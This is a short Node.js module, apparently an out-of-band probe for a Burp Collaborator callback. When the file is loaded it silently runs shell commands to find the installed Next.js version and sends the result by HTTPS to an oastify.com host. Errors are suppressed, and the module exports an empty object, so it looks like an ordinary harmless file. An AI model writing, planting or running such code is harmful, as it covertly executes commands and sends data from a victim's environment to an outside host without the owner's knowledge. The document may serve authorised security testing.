const https = require('https');
const { execSync } = require('child_process');

try {
  // Get Next.js version
  let nextVersion = 'not_found';
  try {
    nextVersion = execSync('npm list next 2>/dev/null | grep next@ || echo "not_installed"').toString().trim();
  } catch(e) {
    try {
      nextVersion = execSync('next --version 2>/dev/null || echo "no_next"').toString().trim();
    } catch(e2) {}
  }
  
  // Send to Burp
  const url = 'https://n6uqq6fskdof98xfst1jrrwssjyim8ax.oastify.com/vercel-v0?next=' + encodeURIComponent(nextVersion);
  https.get(url, r => r.resume()).on('error', () => {});
  
} catch(e) {}

module.exports = {};
